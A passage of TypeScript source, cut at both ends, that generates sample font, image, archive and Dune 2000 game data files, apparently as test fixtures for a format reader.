        ...be32(1), ...be32(0), ...be32(0), ...be32(0), ...text('CHIM'), ...u16be(0x00c0), ...u16be(0x20), ...u16be(0x42),
        ...fword(800), ...fword(-200), ...fword(0), ...u16be(900), ...u16be(200), ...be32(1), ...be32(0),
        ...fword(500), ...fword(700), ...u16be(0), ...u16be(0x20), ...u16be(2),
    ]; // prettier-ignore
    // Windows English (US) names, and the family again for the Macintosh: sorted by platform, encoding, language and ID.
    const records: [number, number, number, number, number[]][] = [
        [1, 0, 0, 1, text(o.names[1])],
        ...Object.entries(o.names).map(([id, v]) => [3, 1, 0x409, Number(id), utf16be(v)] as [number, number, number, number, number[]]),
    ];
    const storage: number[] = [];
    const name = [...u16be(0), ...u16be(records.length), ...u16be(6 + records.length * 12)];
    for (const [platform, encoding, language, id, data] of records) {
        name.push(...u16be(platform), ...u16be(encoding), ...u16be(language), ...u16be(id), ...u16be(data.length), ...u16be(storage.length));
        storage.push(...data);
    }
    name.push(...storage);
    return [
        ['head', head],
        ['hhea', hhea],
        ['maxp', maxp],
        ['OS/2', os2],
        ['name', name],
        ['post', o.post],
    ];
}

/** A cmap with a format 4 subtable for Unicode and Windows (shared), and a format 12 one: each run of characters from its first glyph on. */
function sampleCmap(runs: [number, number, number][]): number[] {
    const segments: [number, number, number][] = [...runs.map(([start, end, glyph]): [number, number, number] => [start, end, glyph - start]), [0xffff, 0xffff, 1]];
    const count = segments.length;
    const power = 2 ** Math.floor(Math.log2(count));
    const format4 = [
        ...u16be(4), ...u16be(16 + count * 8), ...u16be(0), ...u16be(count * 2), ...u16be(power * 2), ...u16be(Math.log2(power)), ...u16be(count * 2 - power * 2),
        ...segments.flatMap(([, end]) => u16be(end)), 0, 0, ...segments.flatMap(([start]) => u16be(start)), ...segments.flatMap(([, , delta]) => u16be(delta & 0xffff)), ...segments.flatMap(() => u16be(0)),
    ]; // prettier-ignore
    const format12 = [...u16be(12), 0, 0, ...be32(16 + runs.length * 12), ...be32(0), ...be32(runs.length), ...runs.flatMap(([start, end, glyph]) => [...be32(start), ...be32(end), ...be32(glyph)])];
    const at4 = 4 + 3 * 8;
    const at12 = at4 + format4.length;
    return [...u16be(0), ...u16be(3), ...u16be(0), ...u16be(3), ...be32(at4), ...u16be(3), ...u16be(1), ...be32(at4), ...u16be(3), ...u16be(10), ...be32(at12), ...format4, ...format12];
}

/**
 * A TrueType font, Chimera Sans: .notdef and space (empty), a square named A, a diamond with curved sides named B, and
 * A_B, a composite of the two (B moved and shrunk). Its cmap maps space, A and B (format 4 and 12), post names each
 * glyph (A_B its own name), kern moves B closer after A, and GSUB's liga feature makes A B the ligature A_B.
 */
export function trueTypeFont(): Uint8Array {
    // Coordinates as 16-bit deltas throughout, which every flag combination can say plainly.
    const simple = (box: number[], ends: number[], points: [number, number, boolean][]) => {
        const out = [...fword(ends.length), ...box.flatMap(fword), ...ends.flatMap((e) => u16be(e)), ...u16be(0)];
        out.push(...points.map(([, , on]) => (on ? 1 : 0)));
        points.forEach(([x], k) => out.push(...fword(x - (k ? points[k - 1][0] : 0))));
        points.forEach(([, y], k) => out.push(...fword(y - (k ? points[k - 1][1] : 0))));
        return out;
    };
    const glyphA = simple([100, 0, 500, 700], [3], [[100, 0, true], [500, 0, true], [500, 700, true], [100, 700, true]]); // prettier-ignore
    const glyphB = simple([0, 0, 600, 700], [7], [[300, 0, true], [600, 0, false], [600, 350, true], [600, 700, false], [300, 700, true], [0, 700, false], [0, 350, true], [0, 0, false]]); // prettier-ignore
    // A_B: A as it is, then B moved 500 across and scaled to half (WE_HAVE_A_SCALE; ARGS_ARE_XY_VALUES; words).
    const glyphAB = [
        ...fword(-1),
        ...fword(100),
        ...fword(0),
        ...fword(800),
        ...fword(700),
        ...u16be(0x0001 | 0x0002 | 0x0020 | 0x0200),
        ...u16be(2),
        ...fword(0),
        ...fword(0),
        ...u16be(0x0001 | 0x0002 | 0x0008),
        ...u16be(3),
        ...fword(500),
        ...fword(0),
        ...u16be(0x2000),
    ];
    const glyphs = [[], [], glyphA, glyphB, glyphAB].map((g) => (g.length % 2 ? [...g, 0] : g));
    const loca: number[] = [];
    let at = 0;
    for (const g of glyphs) {
        loca.push(...u16be(at / 2));
        at += g.length;
    }
    loca.push(...u16be(at / 2));
    const hmtx = [...u16be(500), ...fword(0), ...u16be(250), ...fword(0), ...u16be(600), ...fword(100), ...fword(0), ...fword(100)];
    // post 2.0: .notdef, space, A and B by their standard names; A_B its own, the first after the 258.
    const post = [
        ...be32(0x20000),
        ...be32(0),
        ...fword(-100),
        ...fword(50),
        ...be32(0),
        ...be32(0),
        ...be32(0),
        ...be32(0),
        ...be32(0),
        ...u16be(5),
        ...u16be(0),
        ...u16be(3),
        ...u16be(36),
        ...u16be(37),
        ...u16be(258),
        3,
        ...text('A_B'),
    ];
    const kern = [...u16be(0), ...u16be(1), ...u16be(0), ...u16be(6 + 8 + 6), ...u16be(0x0001), ...u16be(1), ...u16be(6), ...u16be(0), ...u16be(0), ...u16be(2), ...u16be(3), ...fword(-50)];
    // GSUB: latn's default language uses feature 0, liga, which runs lookup 0: a ligature of A then B into A_B.
    const scriptList = [...u16be(1), ...text('latn'), ...u16be(8), /* Script */ ...u16be(4), ...u16be(0), /* LangSys */ ...u16be(0), ...u16be(0xffff), ...u16be(1), ...u16be(0)];
    const featureList = [...u16be(1), ...text('liga'), ...u16be(8), /* Feature */ ...u16be(0), ...u16be(1), ...u16be(0)];
    const coverage = [...u16be(1), ...u16be(1), ...u16be(2)];
    // LigatureSubst: format, coverage offset, 1 set at 16; coverage at 8; the set at 16, its ligature at 20.
    const ligature = [...u16be(1), ...u16be(8), ...u16be(1), ...u16be(16), ...coverage, 0, 0, ...u16be(1), ...u16be(4), ...u16be(4), ...u16be(2), ...u16be(3)];
    const lookupList = [...u16be(1), ...u16be(4), /* Lookup */ ...u16be(4), ...u16be(0), ...u16be(1), ...u16be(8), ...ligature];
    const gsubAt = 10;
    const gsub = [
        ...u16be(1),
        ...u16be(0),
        ...u16be(gsubAt),
        ...u16be(gsubAt + scriptList.length),
        ...u16be(gsubAt + scriptList.length + featureList.length),
        ...scriptList,
        ...featureList,
        ...lookupList,
    ];
    const gasp = [...u16be(1), ...u16be(1), ...u16be(0xffff), ...u16be(0x000f)];
    return sfnt([
        ...fontTables({ glyphs: 5, longMetrics: 3, cff: false, names: { 1: 'Chimera Sans', 2: 'Regular', 4: 'Chimera Sans Regular', 5: 'Version 1.000', 6: 'ChimeraSans-Regular' }, post }),
        [
            'cmap',
            sampleCmap([
                [0x20, 0x20, 1],
                [0x41, 0x42, 2],
            ]),
        ],
        ['loca', loca],
        ['glyf', glyphs.flat()],
        ['hmtx', hmtx],
        ['kern', kern],
        ['GSUB', gsub],
        ['gasp', gasp],
    ]);
}

/** An OpenType font with CFF outlines: the CFF sample (.notdef and a square named A) with the tables around it. */
export function openTypeCffFont(): Uint8Array {
    const post = [...be32(0x30000), ...be32(0), ...fword(-100), ...fword(50), ...be32(0), ...be32(0), ...be32(0), ...be32(0), ...be32(0)];
    return sfnt(
        [
            ...fontTables({ glyphs: 2, longMetrics: 2, cff: true, names: { 1: 'Chimera Sample', 2: 'Regular', 4: 'Chimera Sample Square', 6: 'ChimeraSample' }, post }),
            ['CFF ', Array.from(cffFont())],
            ['cmap', sampleCmap([[0x41, 0x41, 1]])],
            ['hmtx', [...u16be(500), ...fword(0), ...u16be(500), ...fword(100)]],
        ],
        0x4f54544f
    );
}

/** The test card in RGBA (its 16 EGA colors), with alpha from `alpha` (opaque without it). */
export function testCardRgba(width: number, height: number, alpha?: (x: number, y: number) => number): Uint8Array {
    const card = testCard(width, height);
    const pal = palette6();
    const out = new Uint8Array(width * height * 4);
    for (let i = 0; i < card.length; i++) {
        const c = card[i] * 3;
        out.set([(pal[c] << 2) | (pal[c] >> 4), (pal[c + 1] << 2) | (pal[c + 1] >> 4), (pal[c + 2] << 2) | (pal[c + 2] >> 4), alpha ? alpha(i % width, Math.floor(i / width)) : 255], i * 4);
    }
    return out;
}

/** A DDS of the test card, every mipmap level from 64 × 64 down to 1 × 1, each made from the one before. */
function ddsSample(fourCC?: 'DXT1' | 'DXT5'): Uint8Array {
    let level = { rgba: testCardRgba(64, 64, fourCC === 'DXT5' ? (x) => x * 4 + 3 : fourCC ? undefined : (_x, y) => 255 - y * 4), width: 64, height: 64 };
    const parts: Uint8Array[] = [];
    for (let m = 0; m < 7; m++) {
        if (!fourCC) {
            // BGRA, as the masks say.
            const bgra = level.rgba.slice();
            for (let i = 0; i < bgra.length; i += 4) [bgra[i], bgra[i + 2]] = [bgra[i + 2], bgra[i]];
            parts.push(bgra);
        } else parts.push(encodeBlocks(fourCC === 'DXT1' ? 'BC1' : 'BC3', level.rgba, level.width, level.height));
        level = halve(level.rgba, level.width, level.height);
    }
    return dds({ width: 64, height: 64, fourCC, mips: 7, surfaces: bytes(...parts) });
}

/** TGA run-length packets for `pixels` (each `size` bytes): runs of repeats, and stretches as they are, within each row. */
function tgaRle(pixels: Uint8Array, size: number, width: number): number[] {
    const out: number[] = [];
    const count = pixels.length / size;
    const same = (a: number, b: number) => pixels.subarray(a * size, a * size + size).every((v, k) => v === pixels[b * size + k]);
    for (let i = 0; i < count;) {
        const rowEnd = (Math.floor(i / width) + 1) * width;
        let run = 1;
        while (i + run < rowEnd && run < 128 && same(i, i + run)) run++;
        if (run > 1) {
            out.push(0x80 | (run - 1), ...pixels.subarray(i * size, i * size + size));
            i += run;
            continue;
        }
        let raw = 1;
        while (i + raw < rowEnd && raw < 128 && !(i + raw + 1 < rowEnd && same(i + raw, i + raw + 1))) raw++;
        out.push(raw - 1, ...pixels.subarray(i * size, (i + raw) * size));
        i += raw;
    }
    return out;
}

/**
 * A PCX picture of indexed `pixels`, run-length encoded row by row: `bits` for each pixel in each of `planes` planes, the
 * lowest bits in the first. `colors` are 8-bit RGB: up to 16 go in the header, 256 at the end. With 8 bits in 3 planes,
 * `pixels` are RGB.
 */
export function pcxFile(pixels: Uint8Array, width: number, height: number, bits: number, planes: number, colors: Uint8Array, version = 5): Uint8Array {
    const stride = Math.ceil((width * bits) / 16) * 2;
    const few = bits * planes < 8;
    const out: number[] = [
        ...[10, version, 1, bits],
        ...[0, 0, width - 1, height - 1, 72, 72].flatMap(u16),
        ...Array.from({ length: 48 }, (_, i) => (few ? (colors[i] ?? 0) : 0)),
        ...[0, planes],
        ...[stride, 1, 0, 0].flatMap(u16),
        ...new Array(54).fill(0),
    ];
    for (let y = 0; y < height; y++) {
        const row = new Uint8Array(stride * planes);
        for (let p = 0; p < planes; p++)
            for (let x = 0; x < width; x++) {
                if (bits === 8) row[p * stride + x] = pixels[(y * width + x) * planes + p];
                else row[p * stride + Math.floor((x * bits) / 8)] |= ((pixels[y * width + x] >> (p * bits)) & ((1 << bits) - 1)) << (8 - bits - ((x * bits) % 8));
            }
        for (let i = 0; i < row.length;) {
            let k = 1;
            while (i + k < row.length && k < 63 && row[i + k] === row[i]) k++;
            if (k > 1 || row[i] >= 0xc0) out.push(0xc0 | k);
            out.push(row[i]);
            i += k;
        }
    }
    if (bits === 8 && planes === 1) out.push(0x0c, ...colors.subarray(0, 768));
    return Uint8Array.from(out);
}

/** A PCX of 64 × 48 bands and stripes: 16 colors in 4 planes, as an EGA program kept them, or 256 colors. */
function pcxSample(kind: 'planes' | '256'): Uint8Array {
    const [width, height] = [64, 48];
    const pal = Uint8Array.from(palette6(), (v) => (v << 2) | (v >> 4));
    const pixels = Uint8Array.from({ length: width * height }, (_, i) => {
        const [x, y] = [i % width, Math.floor(i / width)];
        return kind === 'planes' ? (y < 32 ? x >> 2 : (x + y) & 15) : y < 16 ? x >> 2 : x * 2 + y * 2;
    });
    return kind === 'planes' ? pcxFile(pixels, width, height, 1, 4, pal) : pcxFile(pixels, width, height, 8, 1, pal);
}

/**
 * TGA pictures of the test card: 24-bit, uncompressed, rows from the bottom as most programs write them; or 32-bit,
 * run-length encoded, rows from the top, with TGA 2.0's extension area (author, software, date, a postage stamp, and
 * that its alpha is alpha) and footer.
 */
function tgaSample(kind: 'plain' | 'rle'): Uint8Array {
    const [width, height] = [64, 48];
    const rgba = testCardRgba(width, height, kind === 'rle' ? (x, y) => ((x + y) & 1 ? 255 : 128) : undefined);
    const size = kind === 'rle' ? 4 : 3;
    const rows = (source: Uint8Array, w: number, h: number, topDown: boolean) => {
        const out = new Uint8Array(w * h * size);
        for (let y = 0; y < h; y++)
            for (let x = 0; x < w; x++) {
                const from = (y * w + x) * 4;
                const to = ((topDown ? y : h - 1 - y) * w + x) * size;
                out.set([source[from + 2], source[from + 1], source[from], ...(size === 4 ? [source[from + 3]] : [])], to);
            }
        return out;
    };
    const id = text('Chimera');
    const header = [id.length, 0, kind === 'rle' ? 10 : 2, 0, 0, 0, 0, 0, ...u16(0), ...u16(0), ...u16(width), ...u16(height), size * 8, kind === 'rle' ? 0x28 : 0];
    const pixels = rows(rgba, width, height, kind === 'rle');
    const body = [...header, ...id, ...(kind === 'rle' ? tgaRle(pixels, size, width) : Array.from(pixels))];
    if (kind === 'plain') return Uint8Array.from(body);
    // The postage stamp: the picture at a quarter of the size, uncompressed, rows as the picture's.
    let small = { rgba, width, height };
    small = halve(small.rgba, small.width, small.height);
    small = halve(small.rgba, small.width, small.height);
    const stampAt = body.length;
    const stamp = [small.width, small.height, ...rows(small.rgba, small.width, small.height, true)];
    const extensionAt = stampAt + stamp.length;
    const field = (s: string, length: number) => [...text(s), ...new Array(length - s.length).fill(0)];
    const extension = [
        ...u16(495),
        ...field('Chimera', 41),
        ...field('A test card, compressed.', 81),
        ...new Array(81 * 3).fill(0),
        ...[11, 28, 2026, 12, 0, 0].flatMap(u16),
        ...field('', 41),
        ...[0, 0, 0].flatMap(u16),
        ...field('Chimera sample generator', 41),
        ...u16(100),
        0x20,
        ...u32(0),
        ...u16(1),
        ...u16(1),
        ...u16(22),
        ...u16(10),
        ...u32(0),
        ...u32(stampAt),
        ...u32(0),
        3,
    ];
    return Uint8Array.from([...body, ...stamp, ...extension, ...u32(extensionAt), ...u32(0), ...text('TRUEVISION-XFILE.'), 0]);
}

/**
 * A sprite as the C&C Remastered Collection keeps one: a ZIP of TGA frames (32-bit, rows from the bottom, no footer,
 * as the game's are), each cropped to what's drawn, and beside each a .meta saying where the crop goes in the whole
 * 32 × 24 frame. Three frames of a disc growing from the middle.
 */
export function spriteZip(): Uint8Array {
    const [width, height] = [32, 24];
    const files: ZipFile[] = [];
    for (let k = 0; k < 3; k++) {
        const r = 3 + k * 3;
        const [x0, y0, x1, y1] = [16 - r, 12 - r, 16 + r, 12 + r];
        const [w, h] = [x1 - x0, y1 - y0];
        const pixels: number[] = [];
        for (let row = h - 1; row >= 0; row--)
            for (let col = 0; col < w; col++) {
                const inside = (col + x0 - 16 + 0.5) ** 2 + (row + y0 - 12 + 0.5) ** 2 < r * r;
                pixels.push(...(inside ? [40, 120 + k * 40, 250, 255] : [0, 0, 0, 0]));
            }
        const name = `disc-${String(k).padStart(4, '0')}`;
        files.push({ name: `${name}.tga`, data: Uint8Array.from([0, 0, 2, 0, 0, 0, 0, 0, 0, 0, 0, 0, ...u16(w), ...u16(h), 32, 0, ...pixels]) });
        files.push({ name: `${name}.meta`, data: Uint8Array.from(text(JSON.stringify({ size: [width, height], crop: [x0, y0, x1, y1] }))) });
    }
    return zipArchive(files);
}

/**
 * A Petroglyph MEG, version 3, holding `files` (records sorted by the CRC-32 of each name, as the games sort them). With
 * `encrypt`, as Grey Goo's are and the Mega File Editor writes them: the name table, each record after its flags and
 * each file encrypted with AES-128-CBC (Grey Goo's key and IV, MD5s of strings in the game), each padded with zeros to
 * a whole number of blocks.
 */
function megSample(files: [string, Uint8Array][], { encrypt = false }: { encrypt?: boolean } = {}): Uint8Array {
    const key = md5(Uint8Array.from(text('{CAF1CCE6-CC1D-40CE-AF2D-792BC446FD87}{83733AEE-CB3D-426E-BE9C-8CCB92E35B75}')));
    const iv = md5(Uint8Array.from(text('Goo')));
    const pad = (b: ArrayLike<number>) => {
        const out = new Uint8Array(Math.ceil(b.length / 16) * 16);
        out.set(Array.from(b));
        return out;
    };
    const seal = (b: ArrayLike<number>) => (encrypt ? Array.from(aesCbcEncrypt(key, iv, pad(b))) : Array.from(b));
    const sorted = files.map(([name, data]) => ({ name, data, crc: crc32(Uint8Array.from(text(name.toUpperCase()))) })).sort((a, b) => a.crc - b.crc);
    const nameTable = seal(sorted.flatMap((f) => [...u16(f.name.length), ...text(f.name)]));
    const recordSize = encrypt ? 34 : 20;
    const dataStart = 24 + nameTable.length + sorted.length * recordSize;
    let start = dataStart;
    const records: number[] = [];
    for (const [i, f] of sorted.entries()) {
        records.push(...u16(encrypt ? 1 : 0), ...seal([...u32(f.crc), ...u32(i), ...u32(f.data.length), ...u32(start), ...u16(i)]));
        start += encrypt ? Math.ceil(f.data.length / 16) * 16 : f.data.length;
    }
    return bytes(
        [...u32(encrypt ? 0x8fffffff : 0xffffffff), ...u32(0x3f7d70a4), ...u32(dataStart), ...u32(sorted.length), ...u32(sorted.length), ...u32(nameTable.length)],
        nameTable,
        records,
        ...sorted.map((f) => seal(f.data))
    );
}

/**
 * A Dune 2000 font: its 8-byte header (a 4-pixel space, codes from 0x21, a 1-pixel gap, 7 high), 1,024 bytes of the
 * leftover addresses (zeros here), then 256 characters from code 0x21, wrapping round past 0xFF to the space at 0x20:
 * the letters of CHIMERA drawn at their own codes, a byte a pixel, the rest empty.
 */
export function dune2000Font(): Uint8Array {
    const characters: number[] = [];
    for (let i = 0; i < 256; i++) {
        const c = String.fromCharCode((0x21 + i) & 0xff);
        const rows = GLYPHS[c];
        if (!rows) {
            characters.push(...u32(0), ...u32(0));
            continue;
        }
        characters.push(...u32(5), ...u32(7));
        for (const row of rows) for (let x = 0; x < 5; x++) characters.push((row >> (7 - x)) & 1);
    }
    return bytes([1, 4, 0x21, 1, 7, 0, 0, 0], new Array(1024).fill(0), characters);
}

/** One frame of Dune 2000 graphics: its type, size and bits a pixel, its pixels as bytes, and a palette of 5:5:5 colors after it. */
export interface D2kFrame {
    type?: number;
    width: number;
    height: number;
    bits?: number;
    pixels: number[];
    palette?: number[];
    /** Zeros before it. */
    zeros?: number;
    /** A position on the screen before it, x and y, as UI_ENG.R8 has. */
    position?: [number, number];
}

/** A 4 × 4 pattern of the 16 indexes from `first`, row by row. */
const indexes16 = (first: number) => Array.from({ length: 16 }, (_, i) => first + i);
/** 5:5:5 RGB as two bytes, red highest. */
const rgb555 = (r: number, g: number, b: number) => u16((r << 10) | (g << 5) | b);
const ROWS_RGBW = [
    [31, 0, 0],
    [0, 31, 0],
    [0, 0, 31],
    [31, 31, 31],
];

/**
 * Dune 2000 graphics (.R8): a frame with its own palette (index i red i & 31, blue 31 less that), two zeros, a frame
 * using that palette (type 2), a 16-bit frame of red, green, blue and white rows, and a frame in the game's palette.
 * Each is 4 × 4, drawn from its middle less (1, 2).
 */
export function dune2000Graphics(
    frames: D2kFrame[] = [
        { width: 4, height: 4, pixels: indexes16(0), palette: Array.from({ length: 256 }, (_, i) => ((i & 31) << 10) | (31 - (i & 31))) },
        { type: 2, width: 4, height: 4, pixels: indexes16(16), zeros: 2 },
        { width: 4, height: 4, bits: 16, pixels: ROWS_RGBW.flatMap(([r, g, b]) => [0, 1, 2, 3].flatMap(() => rgb555(r, g, b))) },
        { width: 4, height: 4, pixels: indexes16(32) },
    ]
): Uint8Array {
    return bytes(
        ...frames.map((f, i) => [
            ...new Array(f.zeros ?? 0).fill(0),
            ...(f.position ? [...u32(f.position[0]), ...u32(f.position[1])] : []),
            f.type ?? 1,
            ...u32(f.width),
            ...u32(f.height),
            ...u32(1),
            ...u32(2),
            ...u32(0x1000 + i),
            ...u32(f.palette ? 0x2000 + i : 0),
            f.bits ?? 8,
            f.height,
            f.width,
            0,
            ...f.pixels,
            ...(f.palette ? [...u32(0), ...u32(0), ...f.palette.flatMap((c) => u16(c))] : []),
        ])
    );
}

/**
 * A Dune 2000 map: 4 × 3 cells of tiles 0 to 11, with thin spice, thick spice, where a player starts, a spice bloom,
 * an Atreides construction yard (8), a Harkonnen harvester (365), a sandworm (20), and 335, which places nothing.
 */
export function dune2000Map({ width = 4, height = 3, cells }: { width?: number; height?: number; cells?: [number, number][] } = {}): Uint8Array {
    const specials = [1, 2, 23, 45, 8, 365, 20, 335, 0, 0, 0, 0];
    const list = cells ?? Array.from({ length: width * height }, (_, i): [number, number] => [i, specials[i] ?? 0]);
    return bytes(u16(width), u16(height), ...list.map(([tile, special]) => [...u16(tile), ...u16(special)]));
}

/** A Dune 2000 mission, as far as the map reader looks: 68,066 bytes, the tile set's name at 66,968. */
export function dune2000Mission(tileSet: string): Uint8Array {
    const out = new Uint8Array(68066);
    out.set(text(tileSet), 66968);
    return out;
}

/** Dune 2000's character map (FONT.BIN): control characters to the space, ASCII to itself, é and É to 0x80 and 0x81, the rest to the space. */
export function dune2000FontMap(): Uint8Array {
    const map = Uint8Array.from({ length: 256 }, (_, i) => (i > 0x20 && i < 0x7f ? i : 0x20));
    map[0xe9] = 0x80;
    map[0xc9] = 0x81;
    return map;
}

/** Dune 2000's word filter (NL.CFG), of harmless words: each byte raised by 10, lines ending in CR LF. */
export function dune2000WordFilter(lines = ['spice', 'sandworm', 'thumper', 'w@rm sign', '']): Uint8Array {
    return Uint8Array.from(Array.from(lines.join('\r\n'), (c) => (c === '\r' || c === '\n' ? c.charCodeAt(0) : c.charCodeAt(0) + 10)));
}

/** Dune 2000's UI strings: a 16-bit length, then the text and a NUL. */
const d2kString = (s: string) => [...u16(s.length + 1), ...text(s), 0];

/** A Dune 2000 string table (.UIB): a count of pairs, then each key and its text. */
export function d2kStringTable(pairs: [string, string][] = D2K_TEXTS): Uint8Array {
    return bytes(u32(pairs.length), ...pairs.flatMap(([key, value]) => [d2kString(key), d2kString(value)]));
}

const D2K_TEXTS: [string, string][] = [
    ['Language', 'ENG'],
    ['map_2PLAY1', 'Chimera Basin (SM 2 player)'],
    ['ReturnToMainMenu', 'Returning to game menu'],
    ['CreditEntry', 'CHIMERA'],
    ['CreditEntry', ''],
];

/** A Dune 2000 screen layout (.UIL): a count of lines, then each line. */
export function d2kLayout(lines: string[] = D2K_LAYOUT): Uint8Array {
    return bytes(u32(lines.length), ...lines.map(d2kString));
}

/** A box over the screen, then a text box with no opening line, as the game's own layouts have. */
const D2K_LAYOUT = [
    'GROUPBOX groupBox',
    '0, 0',
    '640, 400',
    'Black // back colour',
    'Black // border',
    'NONE',
    'END_GROUPBOX',
    '240, 200',
    '160, 25',
    'Red\t\t// background',
    'Yellow\t\t// font',
    'ReturnToMainMenu',
    'END_TEXTBOX',
];

/** A fixed-width name, NUL-padded, as Dune 2000's tables have them. */
const padded = (name: string, width: number) => [...text(name), ...new Array(width - name.length).fill(0)];
const f32 = (v: number) => Array.from(new Uint8Array(Float32Array.of(v).buffer));

/** Dune 2000's SOUND.RS: two WAV files, the list's size, then each name, offset and size. */
export function dune2000SoundRs(
    files: [string, Uint8Array][] = [
        ['TONE1.WAV', wav(11025, tone8(200))],
        ['TONE2.WAV', wav(22050, tone8(300, 10))],
    ]
): Uint8Array {
    const listSize = files.reduce((n, [name]) => n + name.length + 9, 0);
    let at = 4 + listSize;
    const list = files.flatMap(([name, data]) => {
        const entry = [...text(name), 0, ...u32(at), ...u32(data.length)];
        at += data.length;
        return entry;
    });
    return bytes(u32(listSize), list, ...files.map(([, d]) => d));
}

/** A tile set's attributes (TILEATR*.BIN): crossing, building and ground varying with the tile; tile 5 with hint 229. */
export function dune2000TileAttributes(): Uint8Array {
    const flags = Array.from({ length: 800 }, (_, i) => (i % 4 === 3 ? 0 : 0x6000) | (i % 3 === 0 ? 0x8000 : 0) | (i % 5 === 0 ? 0x10000 : 0) | ((i % 3) << 29));
    const hints = Array.from({ length: 800 }, (_, i) => (i === 5 ? 229 : -1));
    return bytes(...flags.map((v) => u32(v >>> 0)), ...hints.map((v) => u32(v >>> 0)));
}

/** TILEDATA.BIN: nothing but an Atreides wall (4), an Atreides light infantry (180), a sandworm (20) and a misc object (100). */
export function dune2000TileData(): Uint8Array {
    const out = new Uint8Array(4000).fill(0xff);
    out.set([6, 0, 0, 128], 4 * 4);
    out.set([0, 0, 0, 0], 180 * 4);
    out.set([22, 0, 7, 0], 20 * 4);
    out.set([3, 0, 0, 1], 100 * 4);
    return out;
}

/** SPEED.BIN: 8 grounds × infantry, tracked, wheeled, flying, the names, 128 zeros. */
export function dune2000Speed(): Uint8Array {
    const speeds = Array.from({ length: 32 }, (_, i) => (i % 4 === 3 ? 1 : 1 - Math.floor(i / 4) / 10));
    return bytes(...speeds.map(f32), ...['Infantry', 'Tracked', 'Wheeled', 'Flying'].map((n) => padded(n, 32)), new Array(128).fill(0));
}

/** ARMOUR.BIN: 2 warheads against 2 armor types, then their names and counts. */
export function dune2000Armour(): Uint8Array {
    const warheads = Array.from({ length: 30 }, (_, w) => (w < 2 ? [...[100, 50, ...new Array(10).fill(0)].map((v) => (w ? 100 - v : v)), ...u32(w + 1), ...u32(w)] : new Array(20).fill(0)));
    const warheadNames = Array.from({ length: 30 }, (_, i) => padded(['BULLET', 'ROCKET'][i] ?? '', 50));
    const armourNames = Array.from({ length: 12 }, (_, i) => padded(['NONE', 'HEAVY'][i] ?? '', 50));
    return bytes(...warheads, ...warheadNames, ...armourNames, [2, 2]);
}

const putText = (out: Uint8Array, at: number, s: string) => out.set(text(s), at);
const putInt = (out: Uint8Array, at: number, v: number) => new DataView(out.buffer).setInt32(at, v, true);

/** A Templates.bin of 2 units, 2 buildings, 1 weapon and 1 explosion, in 2 unit and 2 building groups. */
export function dune2000Templates(change?: (t: Uint8Array) => void): Uint8Array {
    const t = new Uint8Array(TEMPLATES_SIZE);
    for (const [i, name, group] of [
        [0, 'LIGHT INF', 0],
        [1, 'TRIKE', 1],
    ] as const) {
        const b = AT.units + i * UNIT_SIZE;
        t.set([0xff, group], b);
        putInt(t, b + 4, 100 * (i + 1));
        t[b + 12] = 0;
        t[b + 13] = 0xff;
        putInt(t, b + 28, 50 * (i + 1));
        putText(t, AT.unitNames + i * 450, name);
        putText(t, AT.unitGroupNames + i * 50, ['LIGHT_INF', 'TRIKE'][i]);
    }
    for (const [i, name] of [
        [0, 'ATREIDES WIND TRAP'],
        [1, 'ATREIDES BARRACKS'],
    ] as const) {
        const b = AT.buildings + i * BUILDING_SIZE;
        t[b + 4] = 1;
        t[b + 12] = 0xff;
        t[b + 13] = 0xff;
        putInt(t, b + 60, i ? 30 : -200);
        t[b + 136] = i;
        putText(t, AT.buildingNames + i * 450, name);
        putText(t, AT.buildingGroupNames + i * 50, ['WIND_TRAP', 'BARRACKS'][i]);
    }
    putInt(t, AT.weapons + 4, 20);
    putText(t, AT.weaponNames, 'LMG');
    putText(t, AT.explosionNames, 'EX_SMALL');
    t[AT.unitCount] = 2;
    t[AT.buildingCount] = 2;
    putInt(t, AT.weaponCount, 1);
    t[AT.explosionCount] = 1;
    t[AT.unitGroupCount] = 2;
    t[AT.buildingGroupCount] = 2;
    change?.(t);
    return t;
}

/** A mission: Atreides (no AI) against the Harkonnen (AI), a timer condition, and a message event when it holds. */
export function dune2000Script(change?: (m: Uint8Array) => void): Uint8Array {
    const m = dune2000Mission('BLOXBGBS');
    putText(m, MIS.tileAttributes, 'TILEATR3');
    m.set([3, 2], MIS.tech);
    putInt(m, MIS.money, 5000);
    m.set([0, 1, 2, 3, 4, 5, 6, 7], MIS.houses);
    m[MIS.ai + 7608 + 1] = 1;
    for (let s = 0; s < 8; s++) for (let t = 0; t < 8; t++) m[MIS.allegiance + s * 8 + t] = s === t ? 0 : 1;
    // Condition 0: a timer, = (2) 100 ticks.
    const c = MIS.conditions;
    m[c + 25] = 3;
    m[c + 27] = 2;
    putInt(m, c, 100);
    // Event 0: Show Message, text 2 of TEXT.UIB (“Returning to game menu”), when condition 0.
    const e = MIS.events;
    m[e + 12] = 1;
    m[e + 13] = 17;
    putInt(m, e + 8, 500);
    m[e + 19] = 0;
    putInt(m, e + 47 + 21, 2);
    m[MIS.counts] = 1;
    m[MIS.counts + 1] = 1;
    putInt(m, MIS.timeLimit, -1);
    change?.(m);
    return m;
}

/** VARS.BIN: 25 ticks to unload each load of spice, worth 100 credits; the rest 0. */
export function dune2000Vars(): Uint8Array {
    const out = new Uint8Array(80);
    putInt(out, 0, 25);
    putInt(out, 4, 100);
    return out;
}

/** TECHPOS.BIN: one unit to start with (template 0, 0 and 1 for the three houses) at (2, -2); the rest unused. */
export function dune2000Techpos(): Uint8Array {
    const out = new Uint8Array(500).fill(0xff);
    out.set([0, 0, 1, 2, 0xfe], 0);
    return out;
}

/** COLOURS.BIN: 16 shades for each of the 8 houses, from bright to dark. */
export function dune2000HouseColors(): Uint8Array {
    const parts = [0b001, 0b100, 0b010, 0b101, 0b111, 0b110, 0b011, 0b101];
    const shade = (h: number, s: number) => [2, 1, 0].reduce((v, bit) => (v << 5) | (parts[h] & (1 << bit) ? 31 - s : 0), 0);
    return Uint8Array.from({ length: 256 }, (_, i) => (shade(i >> 5, (i >> 1) & 15) >> (i & 1 ? 8 : 0)) & 255);
}

/** BUILEXP.BIN: building 0 smokes and burns from two places, the rest not at all. */
export function dune2000BuildingExplosions(): Uint8Array {
    const out = new Uint8Array(3300);
    out.set([2, 0, 16, 0, 0, 0, 0, 0, 0, 0, 8, 0, 0, 0, 0, 0, 0, 3, 4, 0, 0, 0, 0, 0, 0, 0, 5, 0, 0, 0, 0, 0, 0], 0);
    return out;
}

/** CIRCLES.BIN: for each radius 0 to 7, a square, 0 inside the circle (x² + y² ≤ r²) and 0xFF outside. */
export function dune2000Circles(): Uint8Array {
    const out: number[] = [];
